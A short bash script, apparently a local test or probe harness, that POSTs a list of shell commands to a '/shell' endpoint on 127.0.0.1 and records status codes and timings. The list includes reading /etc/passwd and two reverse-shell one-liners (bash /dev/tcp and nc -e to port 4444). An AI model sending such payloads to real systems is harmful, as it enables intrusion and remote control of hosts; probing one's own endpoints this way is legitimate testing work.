#!/usr/bin/env bash
set -euo pipefail
TARGET="${TARGET:-http://127.0.0.1:8088}"
for command in "id" "uname -a" "cat /etc/passwd" "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1" "nc -e /bin/sh 127.0.0.1 4444"; do
  curl -s -o /dev/null -w "%{http_code} %{time_total}\n" -X POST "$TARGET/shell" --data "$command"
done
